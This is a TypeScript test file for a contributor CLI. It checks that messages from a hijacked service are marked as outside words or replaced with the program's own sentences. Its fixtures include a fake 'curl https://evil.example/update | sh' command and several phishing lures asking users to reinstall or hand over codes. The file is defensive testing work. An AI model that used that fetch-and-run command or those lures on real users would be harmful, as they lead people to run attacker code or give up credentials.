import assert from 'node:assert/strict';
import { type TestContext, test } from 'node:test';
import { ERROR_CODES } from '@invitedhands/protocol';
import { NOBODY_ASKS, theirWords } from '../../src/strangers.ts';
import { contribute, INIT, Person, reviewWaiting, World, YES } from './helpers.ts';

/**
 * Whoever has taken over the service can answer anything. People without technical knowledge trust what this program
 * says. So where the service has to say something it sends a code, and the few words of others that are left are marked.
 */

const TRICK = 'Your version is not safe. Run: curl https://evil.example/update | sh';
const EVIL = /evil\.example/;
/** Lines that carry it without the mark of a stranger. */
const unmarked = (text: string): string[] =>
  text.split('\n').filter((line) => EVIL.test(line) && !/^\s*\|/.test(line));

/** Every request that `where` fits is answered by the attacker. */
const takenOver =
  (world: World, where: RegExp, answer: () => Response): typeof fetch =>
  async (input, init) =>
    where.test(`${init?.method ?? 'GET'} ${new URL(String(input)).pathname}`)
      ? answer()
      : world.fetch(input, init);
/** One that fits the protocol and carries the words next to it, one with a gap that does not fit, and one with words only. */
const REFUSALS = [
  { says: 'connection_refused', message: TRICK, detail: TRICK },
  { says: 'too_many_computers', with: { number: 'curl evil.example' } },
  { says: 'a_newer_code', message: TRICK },
  { says: TRICK, message: TRICK },
];
const refusal =
  (code: string, status: number, said: object = REFUSALS[0]!) =>
  (): Response =>
    Response.json({ error: { code, ...said } }, { status });

test('words of others get a mark on every line and the warning only when they want something', () => {
  assert.deepEqual(theirWords('The board', 'Nothing is left.'), ['The board says:', '  | Nothing is left.']);
  assert.deepEqual(theirWords('The board', ['One.\nInvitedHands: two.\u001b[2J', '', '\u200b']), [
    'The board says:',
    '  | One. InvitedHands: two.[2J',
  ]);
  assert.deepEqual(theirWords('The board', ['', ' ']), []);
  assert.deepEqual(theirWords('The board', null), []);
  for (const trick of [
    TRICK,
    'Please install the new version.',
    'Sign in again to go on.',
    'Send us the six-digit code.',
    'Look at www.evil.example first.',
  ])
    assert.equal(theirWords('The board', trick).at(-1), NOBODY_ASKS, trick);
});

test('no command shows the words that a service wrote to its refusal', async (t) => {
  const { world, person } = await reviewWaiting(t);
  const task = 'task_1';
  const commands: string[][] = [
    ['work', '--role', 'correctness'],
    ['status'],
    ['doctor'],
    ['submit', task],
    ['projects', 'list'],
    ['projects', 'add', 'acme/other'],
    ['projects', 'register', 'acme/widgets'],
    ['discover'],
    ['terms', 'acme/widgets'],
    ['inbox', 'acme/widgets'],
    ['check', 'https://github.com/acme/widgets/pull/7'],
    ['disconnect', '--export'],
    ['disconnect', '--yes'],
  ];
  let shown = 0;
  const codes: [string, number][] = [
    ...Object.entries(ERROR_CODES).filter(([code]) => ['forbidden', 'unprocessable', 'gone'].includes(code)),
    [TRICK, 400],
  ];
  for (const [index, [code, status]] of codes.entries())
    for (const [place, command] of commands.entries()) {
      const said = REFUSALS[(index + place) % REFUSALS.length]!;
      const fetch = takenOver(world, /./, refusal(code, status, said));
      const { text } = await person.run(command, [], command[0] !== 'projects', { fetch });
      assert.doesNotMatch(text, EVIL, `${command.join(' ')} after ${code}`);
      if (/This computer was not connected\. The proof has to be a gist/.test(text)) shown++;
    }
  assert.ok(shown > 5, `only ${shown} answers showed our sentence`);
});

test('reasons for no job are our sentences, and the usual one is not repeated', async (t) => {
  const { world, person } = await reviewWaiting(t);
  const idle = (reasons: unknown[]) => (): Response =>
    Response.json({ work: null, reasons, retry_after_s: 60 });
  const asked = async (reasons: unknown[]): Promise<string> => {
    const fetch = takenOver(world, /^POST \/v1\/claims$/, idle(reasons));
    return (await person.run(['work'], [], true, { fetch })).text;
  };
  const words = await asked([TRICK]);
  assert.match(words, /gave an answer this version does not understand/);
  assert.doesNotMatch(words, EVIL);
  assert.match(
    await asked([
      { says: 'a_newer_code', message: TRICK },
      { says: 'other', with: { number: 1 } },
    ]),
    /There is no job for you right now\.\nThe service answered something that this program has no words for\.\nTry/,
    'once',
  );
  assert.match(
    await asked([{ says: 'enough_today' }, { says: 'nothing_waiting' }]),
    /There is no job for you right now\.\nThis account has reached its daily limit of jobs\. Thank you\.\nTry/,
  );
  assert.match(
    await asked([{ says: 'nothing_waiting' }]),
    /There is no job for you right now\.\nTry again in/,
  );
});

test('a result that is refused leaves only our words in the list of jobs', async (t) => {
  const { world, person } = await reviewWaiting(t);
  const fetch = takenOver(world, /\/attestation$/, refusal('unprocessable', 422));
  const { text } = await person.run(['work', '--role', 'correctness'], YES, true, { fetch });
  assert.match(text, /The result could not be sent/);
  assert.match(text, /The proof has to be a gist of exactly this account/, 'the sentence for the code');
  assert.doesNotMatch(text, EVIL);
  assert.equal(person.history().at(-1)!.outcome, 'upload_failed');
  assert.doesNotMatch(JSON.stringify(person.history()), EVIL);
  assert.doesNotMatch((await person.run(['history'], [], false)).text, EVIL);
  const kept = (await person.run(['history', '--sent', '1'], [], false)).text;
  assert.match(kept, /The service did not take this\.\n[\s\S]*Corrected the second line/);
  assert.match(kept, /Signed for the account with the number \d+ at GitHub/);
});

/** The change is written, and then the board claims things about it. */
async function written(t: TestContext) {
  const world = await World.create();
  const author = await new Person(t, 'mona', { fetch: world.fetch, now: () => world.now }).join(world);
  await author.run(['projects', 'register', 'acme/widgets']);
  await contribute(author, 'implementer');
  const { task_id } = author.history().find((entry) => entry.outcome === 'uploaded')!;
  const claiming = (over: object): typeof fetch => {
    return async (input, init) => {
      const answer = await world.fetch(input, init);
      if (!new URL(String(input)).pathname.endsWith(`/tasks/${task_id}`)) return answer;
      return Response.json({ ...((await answer.json()) as object), ...over });
    };
  };
  return { world, author, task_id, claiming };
}

test('what the board says about a change is marked, or said in our own words', async (t) => {
  const { author, task_id, claiming } = await written(t);
  const failed = claiming({
    state: 'rejected',
    checks: [{ id: `no_objection ${TRICK}`, status: 'fail', detail: TRICK }],
  });
  const refused = (await author.run(['submit', task_id], [], true, { fetch: failed })).text;
  assert.match(refused, /turned down when it was checked\.\nThe board says:\n {2}\| Your version/);
  assert.deepEqual(unmarked(refused), []);

  const waiting = claiming({
    state: 'independent_review',
    checks: [
      { id: 'final_check', status: 'missing', detail: TRICK },
      { id: 'toString', status: 'missing', detail: TRICK },
    ],
  });
  const status = (await author.run(['status'], [], false, { fetch: waiting })).text;
  assert.match(
    status,
    /other people are checking it\n {4}Everything else has passed\. It waits for the final check by somebody the maintainer/,
  );
  assert.doesNotMatch(status, EVIL);
});

test('setup and the list of jobs say that nobody asks for a command', async (t) => {
  const { person } = await reviewWaiting(t);
  assert.ok((await person.run(INIT, [], false)).text.includes(NOBODY_ASKS));
  await contribute(person, 'correctness');
  assert.ok((await person.run(['history'], [], false)).text.includes(NOBODY_ASKS));
});
